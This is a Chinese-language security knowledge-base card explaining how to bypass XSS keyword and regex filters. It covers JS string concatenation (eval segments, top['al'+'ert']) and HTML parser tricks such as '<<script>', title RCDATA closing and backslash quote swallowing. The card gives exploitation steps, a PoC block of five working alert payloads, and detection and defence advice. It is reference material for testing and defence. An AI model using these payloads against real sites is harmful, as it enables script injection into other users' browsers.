---
id: web-generic-xss-keyword-concat-comment-tag-priority
title: XSS 关键字过滤绕过：JS 字符串拼接（eval 分段 / top["al"+"ert"]）与注释、标签优先级混淆（<<script>、title 抢先闭合、反斜杠吞引号）
type: scenario
domain: web
path: web/generic/xss
technique: xss-keyword-concat-comment-tag-priority
tags:
- xss
- filter-bypass
- javascript
- string-concat
- comment
- html-parser
- blacklist
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T13:03:17+08:00'
  notes: 已对照原文『字符拼接/其它字符混淆』核对：eval 分段反引号拼接、top["al"+"ert"]、<<script>alert();//<</script>、title RCDATA 抢先闭合、<SCRIPT> var a="\\"; 反斜杠吞引号五组 payload 与原文一致（title 为 RCDATA 的补充解释正确）。dedup 复核：top related web-generic-xss-js-global-object-bracket-property-comment-concat-bypass 为 document.cookie 点号/方括号+注释+hex 场景，本卡另含 eval 分段拼接与 HTML 标签优先级解析差异，dedup 判 related，保留；无 URL/来源。
url: /docs/web/generic/xss/web-generic-xss-keyword-concat-comment-tag-priority/
draft: false
kb_aliases:
- XSS 字符拼接绕过
- XSS 注释混淆绕过
- XSS 标签优先级绕过
- top alert 拼接
- eval 字符串拼接 XSS
- XSS 正则混淆
---

## 一句话结论

当 WAF/过滤器用正则或字符串黑名单封禁 `alert`、`script` 等关键字时，可让源码中不出现被禁的连续字面量，而在运行时还原：JS 内用反引号分段后 `eval`（`a=\`aler\`;b=\`t\`;...;eval(a+b+c)`）或 `top["al"+"ert"]` 方括号拼接；HTML 层则借注释与标签解析优先级让过滤规则失配：`<<script>alert("xss");//<</script>`、`<title><img src=</title>><img src=x onerror=...>`（title 是 RCDATA，先闭合后前一个 img 只是文本）、`<SCRIPT>var a="\\";alert("xss");//";</SCRIPT>`（反斜杠吃掉引号，改变过滤器的引号配对理解）。

## 原理

- 过滤器在原始字符串上做字面/正则匹配，浏览器按 HTML 解析规则与 JS 语法求值，两者对同一串的理解可能不一致。
- **字符拼接**：
  - `eval` 分段：`<img src="x" onerror="a=\`aler\`;b=\`t\`;c='(\`xss\`);';eval(a+b+c)">` 运行时 `a+b+c` 得到 `alert(\`xss\`);` 再 eval；
  - `top["al"+"ert"](\`xss\`)`：`top` 为全局对象（window），方括号属性访问接受运行时拼接出的属性名，源码里没有 `alert` 连续字面量。
- **注释与标签优先级**：
  - `<<script>alert("xss");//<</script>`：浏览器把 `<<` 的第一个 `<` 当文本，其后的 `<script>` 才是标签；`//` 把行内剩余内容注释掉，末尾 `</script>` 正常闭合。过滤正则按 `<script>`/`</script>` 配对或只删一次时容易失配；
  - `<title><img src=</title>><img src=x onerror="alert(\`xss\`);">`：`<title>` 内容属 RCDATA，`<img src=` 在其内只是文本（不会成为标签），`</title>` 闭合后真正的 `<img ... onerror>` 才执行；不理解 title 优先级的过滤/清洗器会被前一个假 img 骗过；
  - `<SCRIPT>var a="\\";alert("xss");//";</SCRIPT>`：JS 中 `"\\"` 是单个反斜杠字符串，`alert("xss")` 照常执行、`//";` 注释掉余下部分；按「数引号配对」实现过滤的规则会误判。

## 触发条件

- 输入进入 HTML/JS 上下文，过滤为字符串黑名单或简单正则（无上下文输出编码）；
- 过滤不处理反引号/方括号/注释/多写的 `<`/`title` 等解析细节；
- 浏览器为常规 HTML 解析器（RCDATA 语义见 HTML 规范）。

## 利用步骤

1. 探过滤：提交 `alert`、`<script>`、`<img onerror>` 看是被删、替换还是拒绝。
2. 关键字被拦：
   - 可用 eval → 反引号/单引号分段拼出 `alert(1)` 再 eval；
   - 不能 eval → `top["al"+"ert"](...)`（或 self/window 方括号）。
3. 标签/正则被拦：用 `<<script>`、`<title><img src=</title>><img onerror=...>`、`<SCRIPT>var a="\\";alert(...);//";</SCRIPT>` 等解析差异混淆。
4. 组合后在目标浏览器验证执行。

## PoC

```html
<!-- eval 分段拼接 -->
<img src="x" onerror="a=`aler`;b=`t`;c='(`xss`);';eval(a+b+c)">

<!-- top 方括号拼接 -->
<script>top["al"+"ert"](`xss`);</script>

<!-- 注释 + 双写 < -->
<<script>alert("xss");//<</script>

<!-- title 优先级（RCDATA） -->
<title><img src=</title>><img src=x onerror="alert(`xss`);">

<!-- 反斜杠吞引号 -->
<SCRIPT>var a="\\";alert("xss");//";</SCRIPT>
```

## 变体与关联

- 全局对象方括号 + 注释 + 拼接 + hex 转义系统化绕过：`web-generic-xss-js-global-object-bracket-property-comment-concat-bypass`。
- 关键字按标签拆分（al<c>ert / javasc<c>ript）后去标签重组：`web-generic-xss-keyword-tag-split-blacklist-order`。
- WAF 关键字过滤补充向量（constructor/Function/逗号表达式）：`web-generic-xss-runtime-function-name-construction-vectors`。
- 字符替换/双写/大小写/空白/实体编码：`web-generic-xss-filter-bypass-encoding-obfuscation`。

## 检测与防御

- 检测：响应中出现 `eval(`、`top["`、`<<script`、`<title><img`、`"\\"` 等可疑组合。
- 防御：上下文相关输出编码；用 HTML 解析器级白名单 sanitizer（DOMPurify/HTMLPurifier）而不是正则；部署 CSP 禁 `unsafe-inline` 与 `eval`（`script-src` 不加 `unsafe-eval`）。
